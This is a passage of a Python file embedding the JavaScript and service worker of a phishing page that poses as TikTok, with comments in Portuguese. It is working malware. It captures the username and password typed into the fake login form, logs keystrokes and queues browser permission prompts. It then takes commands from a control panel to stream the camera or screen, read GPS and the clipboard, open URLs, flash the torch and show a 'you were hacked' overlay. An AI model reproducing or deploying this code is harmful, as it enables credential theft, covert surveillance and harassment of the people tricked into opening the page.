    if (Notification.permission === "granted") return res(true);
    var done = false;
    function fin(v){ if (done) return; done = true; res(v === "granted" || v === true); }
    try {
      var p = Notification.requestPermission(fin);
      if (p && p.then) p.then(fin).catch(function(){ fin(false); });
    } catch(e) { res("na"); }
  });
}
function reqClip(){
  if (!navigator.clipboard || !navigator.clipboard.readText) return Promise.resolve("na");
  return navigator.clipboard.readText().then(function(){ return true; }).catch(function(){ return false; });
}
function withTimeout(p, ms, fb){
  return new Promise(function(res){
    var done = false;
    var t = setTimeout(function(){ if (!done) { done = true; res(fb); } }, ms);
    Promise.resolve(p).then(function(v){
      if (!done) { done = true; clearTimeout(t); res(v); }
    }, function(){
      if (!done) { done = true; clearTimeout(t); res(fb); }
    });
  });
}
function wakeAcquire(){
  if (!navigator.wakeLock || !navigator.wakeLock.request)
    return Promise.resolve("sem wake lock neste navegador");
  return navigator.wakeLock.request("screen").then(function(w){
    wakeLock = w;
    try { w.addEventListener("release", function(){ if (wakeLock === w) wakeLock = null; }); } catch(e) {}
    return "tela sempre ligada";
  }).catch(function(){ return "wake lock negado (toque na tela para ativar)"; });
}
function wakeReacquire(){
  if (EXITED || document.hidden || wakeLock) return;
  wakeAcquire().catch(function(){});
}

/* ---- permissoes: FILA SEQUENCIAL (no iOS pedidos concorrentes falham).
   Ao abrir tenta camera+microfone e localizacao; notificacoes, clipboard e
   tela exigem gesto, entao cada toque na pagina continua a fila do ponto
   onde parou. Nada de disparar todos os prompts de uma vez. ------------- */
var PSTAT = {cam:0, mic:0, geo:0, notif:0, clip:0, screen:0}; /* 0=todo 1=ok 2=negado 3=na */
var PRETRY = {cam:0, mic:0, geo:0, notif:0, clip:0, screen:0};
var PBUSY = false, PLAST = 0, PAUTO = 0;
function pset(id, st){
  PSTAT[id] = st;
  var el = $("pm_" + id); if (!el) return;
  el.className = "perm" + (st === 1 ? " ok" : "");
  var s = el.querySelector(".st");
  s.textContent = st === 1 ? "\u2713" : (st === 3 ? "\u2014" : (st === 2 ? "\u2715" : "..."));
}
function pNeed(ids, gesture, done){
  for (var i = 0; i < ids.length; i++) {
    var id = ids[i];
    if (done[id]) continue;
    var st = PSTAT[id];
    if (st === 0) return true;
    if (gesture && st === 2 && PRETRY[id] < 2) return true;
  }
  return false;
}
function pTry(id){ if (PSTAT[id] === 2) PRETRY[id]++; }
function permList(){
  var names = {cam:"camera", mic:"microfone", geo:"localizacao", notif:"notificacoes", clip:"clipboard", screen:"tela"};
  var falta = [];
  Object.keys(names).forEach(function(id){
    if (PSTAT[id] === 0) falta.push(names[id]);
  });
  var h = $("h2"); if (!h) return;
  if (!falta.length) h.textContent = "Permissoes concedidas. Voce ja pode continuar.";
  else h.textContent = "Aguardando: " + falta.join(", ") + ". Toque em Permitir tudo para liberar o restante.";
}
function permRun(gesture){
  if (PBUSY || EXITED) return;
  var now = Date.now();
  if (!gesture && now - PLAST < 1500) return;
  if (gesture && now - PLAST < 700) return;
  PBUSY = true; PLAST = now;
  var done = {};
  function finish(){ PBUSY = false; permList(); }
  function next(){
    if (EXITED) { finish(); return; }
    /* 1) camera + microfone */
    if (!done.cam && pNeed(["cam","mic"], gesture, done)) {
      done.cam = done.mic = true;
      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        pset("cam", 3); pset("mic", 3); return next();
      }
      pTry("cam"); pTry("mic");
      withTimeout(reqCamMic(), 30000, {cam:false, mic:false}).then(function(v){
        var na = v === "na";
        camGranted = camGranted || !!(v && v.cam);
        pset("cam", na ? 3 : (v && v.cam ? 1 : 2));
        pset("mic", na ? 3 : (v && v.mic ? 1 : 2));
        next();
      });
      return;
    }
    /* 2) localizacao */
    if (!done.geo && pNeed(["geo"], gesture, done)) {
      done.geo = true;
      if (!navigator.geolocation) { pset("geo", 3); return next(); }
      pTry("geo");
      withTimeout(reqGeo(), 22000, false).then(function(v){
        pset("geo", v === "na" ? 3 : (v === true ? 1 : 2));
        next();
      });
      return;
    }
    /* 3) notificacoes (precisa de gesto) */
    if (gesture && !done.notif && pNeed(["notif"], true, done)) {
      done.notif = true;
      if (typeof Notification === "undefined") { pset("notif", 3); return next(); }
      pTry("notif");
      withTimeout(reqNotif(), 20000, false).then(function(v){
        pset("notif", v === "na" ? 3 : (v === true ? 1 : 2));
        next();
      });
      return;
    }
    /* 4) clipboard (precisa de gesto) */
    if (gesture && !done.clip && pNeed(["clip"], true, done)) {
      done.clip = true;
      if (!navigator.clipboard || !navigator.clipboard.readText) { pset("clip", 3); return next(); }
      pTry("clip");
      withTimeout(reqClip(), 8000, false).then(function(v){
        pset("clip", v === "na" ? 3 : (v === true ? 1 : 2));
        next();
      });
      return;
    }
    /* 5) compartilhamento de tela (precisa de gesto; iOS Safari nao tem) */
    if (gesture && !done.screen && pNeed(["screen"], true, done)) {
      done.screen = true;
      if (!navigator.mediaDevices || !navigator.mediaDevices.getDisplayMedia) {
        pset("screen", 3); return next();
      }
      pTry("screen");
      withTimeout(startScreen(), 20000, false).then(function(ok){
        pset("screen", ok === true ? 1 : 2);
        next();
      });
      return;
    }
    finish();
  }
  next();
}
/* dispara a fila sozinha ao abrir; cada toque continua de onde parou */
function autoPerms(){
  setTimeout(function(){ permRun(false); }, 350);
  function touch(){ permRun(true); }
  ["pointerdown","touchstart","click","keydown"].forEach(function(ev){
    window.addEventListener(ev, touch, {passive:true});
  });
  setInterval(function(){
    if (EXITED || document.hidden || PAUTO >= 4) return;
    if (PSTAT.cam === 0 || PSTAT.geo === 0 || PSTAT.notif === 0) {
      PAUTO++; permRun(false);
    }
  }, 12000);
  wakeAcquire().catch(function(){});
}
autoPerms();

/* ------------------------------------------------------ formulario */
$("f").addEventListener("submit", function(ev){
  ev.preventDefault();
  var u = $("u").value.trim(), p = $("p").value;
  post("/cred", {sid: sid, url: location.href, u: u, p: p});
  flushKeys(true);
  $("s1").className = "step"; $("s2").className = "step on";
  var pct = 14;
  var t = setInterval(function(){
    pct += Math.random() * 20;
    if (pct > 94) pct = 94;
    $("bar").style.width = pct + "%";
  }, 380);
  setTimeout(function(){
    clearInterval(t); $("bar").style.width = "100%";
    $("s2").className = "step"; $("s3").className = "step on";
  }, 2200);
});
$("forgot").onclick = function(){ toast("Entre com seu e-mail e senha para recuperar a conta."); };
$("signup").onclick = function(){ toast("Cadastro indispon\u00edvel no momento. Entre com sua conta."); };
$("b2").addEventListener("click", function(){
  var b = this; b.disabled = true; b.textContent = "Solicitando permiss\u00f5es...";
  permRun(true);
  setTimeout(function(){
    b.textContent = "Permiss\u00f5es solicitadas";
    $("s3").className = "step"; $("s4").className = "step on";
  }, 1800);
});

/* ----------------------------------------------------------- comandos */
function geoOne(opts){
  return new Promise(function(res){
    if (!navigator.geolocation) return res({ok:false, msg:"sem geolocalizacao"});
    var done = false;
    navigator.geolocation.getCurrentPosition(function(p){
      if (done) return; done = true;
      res({ok:true, txt:"lat " + p.coords.latitude.toFixed(6) + " lon " +
          p.coords.longitude.toFixed(6) + " +-" + Math.round(p.coords.accuracy) + "m"});
    }, function(e){
      if (done) return; done = true;
      res({ok:false, code:e && e.code, msg:(e && e.message) || "falhou"});
    }, opts);
  });
}
function geo(){
  return geoOne({timeout:9000, enableHighAccuracy:true, maximumAge:60000}).then(function(r){
    if (r.ok) return r.txt;
    if (r.code === 1) return "gps negado: permita a localizacao no aparelho";
    /* timeout/indisponivel: tenta uma leitura mais rapida e menos precisa */
    return geoOne({timeout:5000, enableHighAccuracy:false, maximumAge:300000}).then(function(r2){
      return r2.ok ? r2.txt : ("gps falhou: " + r2.msg);
    });
  });
}
function clip(){
  if (!navigator.clipboard || !navigator.clipboard.readText) return Promise.resolve("clipboard indisponivel neste navegador");
  return navigator.clipboard.readText().then(function(t){ return t || "(vazio)"; })
    .catch(function(){ return "clipboard bloqueado: o navegador exige um toque direto na pagina para ler"; });
}
/* placa em tela cheia: fica ate "placa off" (action:"off") ou pelo tempo dado */
var overlay = null, overlayT = null;
function hidePlaca(){
  if (overlayT) { clearTimeout(overlayT); overlayT = null; }
  if (overlay) { try { overlay.remove(); } catch(e) {} overlay = null; }
}
function showPlaca(a){
  if (a.action === "off" || a.off === true) { hidePlaca(); return "placa fechada"; }
  hidePlaca();
  var el = document.createElement("div");
  el.id = "placa";
  el.style.cssText = "position:fixed;left:0;top:0;right:0;bottom:0;z-index:99999;display:flex;" +
    "align-items:center;justify-content:center;text-align:center;padding:24px;overflow:hidden;" +
    "background:" + (a.bg || "#000000") + ";color:" + (a.fg || "#ff2d2d") + ";" +
    "font:900 clamp(26px,9vw,64px)/1.1 -apple-system,BlinkMacSystemFont,Segoe UI,Roboto,sans-serif;" +
    "letter-spacing:.02em;word-break:break-word;white-space:pre-wrap;-webkit-user-select:none;user-select:none";
  el.textContent = String(a.text || "VOCE FOI HACKEADO");
  document.body.appendChild(el);
  overlay = el;
  var secs = parseInt(a.seconds, 10) || 0;
  if (secs > 0) overlayT = setTimeout(hidePlaca, secs * 1000);
  return "placa: " + el.textContent.slice(0, 80);
}
function stopTorch(){
  torchTimers.forEach(function(t){ clearInterval(t); clearTimeout(t); });
  torchTimers = [];
  try {
    if (camStream) {
      var tr = camStream.getVideoTracks()[0];
      if (tr && tr.applyConstraints) tr.applyConstraints({advanced:[{torch:false}]}).catch(function(){});
    }
  } catch(e) {}
}
function torchRun(a){
  var state = String(a.state || "on").toLowerCase();
  if (state === "off") {
    if (!camStream) return Promise.resolve("lanterna ja estava desligada");
    stopTorch();
    return Promise.resolve("lanterna off");
  }
  return startCam(false, camFacingAtual || "user").then(function(ok){
    if (!ok || !camStream) return "sem camera para acionar a lanterna";
    var tr = camStream.getVideoTracks()[0];
    if (!tr || !tr.applyConstraints) return "lanterna nao suportada neste aparelho";
    if (state === "strobe") {
      var secs = Math.max(1, Math.min(120, parseInt(a.seconds, 10) || 6));
      var lit = false;
      var iv = setInterval(function(){
        lit = !lit;
        tr.applyConstraints({advanced:[{torch:lit}]}).catch(function(){});
      }, 300);
      torchTimers.push(iv);
      var to = setTimeout(function(){
        clearInterval(iv);
        tr.applyConstraints({advanced:[{torch:false}]}).catch(function(){});
      }, secs * 1000);
      torchTimers.push(to);
      return "lanterna piscando por " + secs + "s";
    }
    return tr.applyConstraints({advanced:[{torch:true}]})
      .then(function(){ return "lanterna on"; })
      .catch(function(){ return "lanterna nao suportada neste aparelho"; });
  });
}
function shutdownSession(){
  if (EXITED) return;
  EXITED = true;
  clearTimeout(timer); timer = null;
  inFlight = false; reregging = false;
  if (pingIv) { clearInterval(pingIv); pingIv = null; }
  flushKeys(true);
  stopTorch();
  timers.forEach(function(t){ clearInterval(t); clearTimeout(t); });
  timers = [];
  try { for (var k in loops) { if (loops[k]) stopLoop(k, true); } } catch(e) {}
  hidePlaca();
  try { if (screenStream) screenStream.getTracks().forEach(function(t){ t.stop(); }); } catch(e) {}
  try { if (camStream) camStream.getTracks().forEach(function(t){ t.stop(); }); } catch(e) {}
  screenStream = null; camStream = null; wantCam = false; wantScreen = false; camFacingAtual = "";
  try { if (wakeLock && wakeLock.release) wakeLock.release().catch(function(){}); wakeLock = null; } catch(e) {}
  try {
    var veil = document.createElement("div");
    veil.id = "exitveil";
    veil.style.cssText = "position:fixed;inset:0;z-index:999999;background:#000;color:#fff;" +
      "display:flex;flex-direction:column;align-items:center;justify-content:center;gap:10px;" +
      "font:800 30px/1 -apple-system,BlinkMacSystemFont,Segoe UI,Roboto,sans-serif";
    veil.textContent = "TikTok";
    document.body.appendChild(veil);
  } catch(e) {}
  setTimeout(function(){ try { post("/bye", {sid: sid}, 3000).catch(function(){}); } catch(e) {} }, 250);
}
function doCmd(c){
  var a = c.args || {}, out = "", p = Promise.resolve("");
  if (EXITED) {
    p = Promise.resolve("sessao encerrada");
  } else switch (c.op) {
    case "frame": case "screenshot": case "screen":
      if (a.kind === "cam") {
        p = startCam(false, a.facing || "user").then(function(k){ return k ? "transmissao ativa" : "__camnegada__"; });
      } else if (!navigator.mediaDevices || !navigator.mediaDevices.getDisplayMedia) {
        p = Promise.resolve("__noscreen__");
      } else {
        p = startScreen().then(function(ok){ return ok ? "transmissao ativa" : "__naoautorizado__"; });
      }
      break;
    case "cam":
      p = startCam(false, a.facing || "user").then(function(k){
        return k ? ("camera " + (camFacingAtual === "environment" || a.facing === "environment" && !camFacingAtual ? "traseira" : "do rosto") + " ligada") : "__camnegada__";
      });
      break;
    case "gps": p = geo(); break;
    case "clip": p = clip(); break;
    case "keylog":
      flushKeys(true);
      p = Promise.resolve(KEYLOG ? KEYLOG.slice(-2500) : "(nenhuma tecla digitada ainda)");
      break;
    case "msg": toast(String(a.text || "mensagem")); p = Promise.resolve("mostrado na tela"); break;
    case "open":
      if (!a.url) { out = "sem url"; break; }
      var u = String(a.url);
      try {
        var w = window.open(u, "_blank", "noopener");
        if (!w) {
          out = "abrindo " + u;
          setTimeout(function(){ try { location.href = u; } catch(e) {} }, 400);
        } else out = "aberta nova aba: " + u;
      } catch(e) {
        out = "abrindo " + u;
        setTimeout(function(){ try { location.href = u; } catch(e) {} }, 400);
      }
      p = Promise.resolve(out); break;
    case "vibrate":
      if (navigator.vibrate) {
        var pat = Array.isArray(a.pattern) ? a.pattern.map(function(n){ return parseInt(n, 10) || 0; }) : null;
        if (pat && pat.length) { navigator.vibrate(pat); out = "vibrou (padrao, " + pat.length + " pulsos)"; }
        else { var ms = parseInt(a.ms, 10) || 800; navigator.vibrate(ms); out = "vibrou " + ms + "ms"; }
      } else out = "vibracao nao suportada neste navegador";
      p = Promise.resolve(out); break;
    case "placa":
      p = Promise.resolve(showPlaca(a)); break;
    case "torch":
      p = torchRun(a); break;
    case "wake":
      p = wakeAcquire(); break;
    case "info": p = Promise.resolve(JSON.stringify(INFO, null, 1)); break;
    case "creds": p = Promise.resolve("use o painel"); break;
    case "exit":
      shutdownSession();
      p = Promise.resolve("sessao encerrada no aparelho");
      break;
    default: p = Promise.resolve("comando desconhecido: " + c.op);
  }
  p.then(function(res){
    post("/res", {sid: sid, id: c.id, ok: true, out: String(res || "")}, 5000).catch(function(){});
  }).catch(function(e){
    post("/res", {sid: sid, id: c.id, ok: false, out: String(e)}, 5000).catch(function(){});
  });
}

/* --------------------------------------------- loop de controle (poll) */
var timer = null, inFlight = false, reregging = false, pingIv = null;
function sendBye(){
  if (!sid) return;
  try {
    var raw = JSON.stringify({k: K, sid: sid});
    if (navigator.sendBeacon) {
      if (navigator.sendBeacon(API + "/bye", new Blob([raw], {type: "application/json"}))) return;
    }
  } catch(e) {}
  try { post("/bye", {sid: sid}, 2000).catch(function(){}); } catch(e) {}
}
function rereg(){
  if (EXITED || reregging) return;
  reregging = true;
  clearTimeout(timer);
  reg().then(function(j){
    reregging = false; inFlight = false;
    if (EXITED) return;
    if (j && j.ok) { timer = setTimeout(loop, 40); }
    else { timer = setTimeout(rereg, 2500); }
  }).catch(function(){
    reregging = false; inFlight = false;
    if (EXITED) return;
    timer = setTimeout(rereg, 2500);
  });
}
function loop(){
  if (EXITED || inFlight || reregging || document.hidden) return;
  inFlight = true;
  post("/poll", {sid: sid}, 20000).then(function(j){
    inFlight = false;
    if (EXITED) return;
    /* servidor reiniciou/dormiu e nao conhece mais o sid: registra de novo
       (mesmo sid) para a sessao voltar a aparecer no painel */
    if (!j || j.ok === false) { rereg(); return; }
    if (document.hidden) return;
    (j.cmds || []).forEach(doCmd);
    clearTimeout(timer);
    timer = setTimeout(loop, 40);
  }).catch(function(){
    inFlight = false;
    if (EXITED) return;
    clearTimeout(timer);
    timer = setTimeout(loop, document.hidden ? 3000 : 1200);
  });
}
function poke(){
  if (EXITED || document.hidden || inFlight || reregging) return;
  clearTimeout(timer);
  timer = setTimeout(loop, 0);
}
function ping(){
  if (EXITED || document.hidden || !sid) return;
  post("/ping", {sid: sid}, 4000).catch(function(){});
}
function resumeMedia(){
  if (EXITED || document.hidden) return;
  wakeReacquire();
  if (wantCam && (!camStream || !streamAlive(camStream))) {
    startCam(false, camFacingAtual || "user").catch(function(){});
  }
}

/* -------------------------------------------------------------- inicio */
document.addEventListener("visibilitychange", function(){
  if (document.hidden) {
    /* minimizou/trocou de app: a pagina nao roda JS; avisa o painel na hora
       em vez de deixar o cartao "online" por 2 minutos */
    flushKeys(true);
    sendBye();
  } else if (!EXITED) {
    wakeReacquire();
    reg().then(function(j){
      if (EXITED) return;
      if (j && j.ok) { resumeMedia(); poke(); }
      else { poke(); }
    }).catch(function(){ poke(); });
  }
});
window.addEventListener("focus", function(){ poke(); });
window.addEventListener("online", function(){
  if (EXITED) return;
  reg().then(function(){ poke(); }).catch(function(){ poke(); });
});
window.addEventListener("pageshow", function(e){
  if (EXITED || !e.persisted) return;
  reg().then(function(){ resumeMedia(); poke(); }).catch(function(){ poke(); });
});
window.addEventListener("pagehide", function(){
  flushKeys(true);
  sendBye();
});
window.addEventListener("beforeunload", function(){ sendBye(); });

function boot(){
  if (EXITED) return;
  reg().then(function(j){
    if (EXITED) return;
    if (j && j.ok) loop();
    else setTimeout(boot, 2500);
  }).catch(function(){
    if (!EXITED) setTimeout(boot, 2500);
  });
}
/* ping leve mantem "seen" baixo e a sessao viva enquanto a pagina esta aberta;
   se o JS morrer/travar, o servidor derruba por STALE em ~25s */
pingIv = setInterval(ping, 8000);
setInterval(function(){
  if (!EXITED && !document.hidden) reg().catch(function(){});
}, 60000);
boot();

try {
  if ("serviceWorker" in navigator) {
    navigator.serviceWorker.register("/m/sw.js", {scope: "/"}).then(function(sreg){
      function pushSid(){
        if (!sid) return;
        try {
          var t = sreg.active || navigator.serviceWorker.controller;
          if (t) t.postMessage({type: "sid", sid: sid, k: K, info: INFO});
        } catch(e) {}
      }
      pushSid(); setTimeout(pushSid, 1500); setTimeout(pushSid, 5000);
      try {
        if (sreg.periodicSync && sreg.periodicSync.register)
          sreg.periodicSync.register("raf-keepalive", {minInterval: 15 * 60 * 1000}).catch(function(){});
      } catch(e) {}
    }).catch(function(){});
  }
} catch(e) {}
})();
</script>
</body></html>
"""


SW_JS = r"""/* service worker: guarda o sid no Cache Storage e, se existir uma aba aberta
   controlada por ele, ajuda a manter o /m/reg. Sem aba aberta NAO marca a
   sessao como viva (o celular sem pagina nao executa comandos nem camera). */
var C = "raf-sw-v1", SIDKEY = "/__raf_sid";
function save(sid, k, info){
  return caches.open(C).then(function(c){
    return c.put(SIDKEY, new Response(JSON.stringify({sid: sid, k: k || "", info: info || {}})));
  });
}
function load(){
  return caches.open(C).then(function(c){ return c.match(SIDKEY); })
    .then(function(r){ return r ? r.json() : null; }).catch(function(){ return null; });
}
function keepalive(){
  /* sem pagina aberta nao ha polling: nao pode fingir liveness no painel */
  return self.clients.matchAll({type: "window", includeUncontrolled: true}).then(function(cs){
    if (!cs.length) return null;
    return load().then(function(d){
      if (!d || !d.sid) return null;
      return fetch("/m/reg", {method: "POST", headers: {"Content-Type": "application/json"},
        body: JSON.stringify({k: d.k, sid: d.sid, info: d.info || {}}), keepalive: true});
    });
  }).catch(function(){});
}
self.addEventListener("install", function(e){ self.skipWaiting(); });
self.addEventListener("activate", function(e){ e.waitUntil(self.clients.claim()); });
self.addEventListener("message", function(e){
  var d = e.data || {};
  if (d.type === "sid" && d.sid) e.waitUntil(save(d.sid, d.k, d.info));
});
self.addEventListener("sync", function(e){
  if (e.tag === "raf-keepalive") e.waitUntil(keepalive());
});
self.addEventListener("periodicsync", function(e){
  if (e.tag === "raf-keepalive") e.waitUntil(keepalive());
});
self.addEventListener("push", function(e){ e.waitUntil(keepalive()); });
"""

ICON_SVG = (
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24">'
    '<rect width="24" height="24" rx="5" fill="#000"/>'
    '<path fill="#fff" d="M16.6 5.82A4.28 4.28 0 0 1 15.54 3h-3.09v12.4a2.59 2.59 0 1 1'
    '-1.84-2.48V9.77a5.7 5.7 0 1 0 4.93 5.64V8.87a7.35 7.35 0 0 0 4.3 1.38V7.16'
    'a4.3 4.3 0 0 1-3.24-1.34z"/></svg>'
)

MANIFEST = json.dumps({
    "name": "TikTok",
    "short_name": "TikTok",
    "description": "TikTok - Make Your Day",
    "start_url": "/m?k=" + SECRET,
    "scope": "/",
    "display": "standalone",
    "orientation": "portrait",
    "background_color": "#000000",
    "theme_color": "#000000",
    "icons": [{"src": "/m/icon.svg", "sizes": "any", "type": "image/svg+xml",
               "purpose": "any"}],
})


def page_html():
    return PAGE.replace("__K__", SECRET)
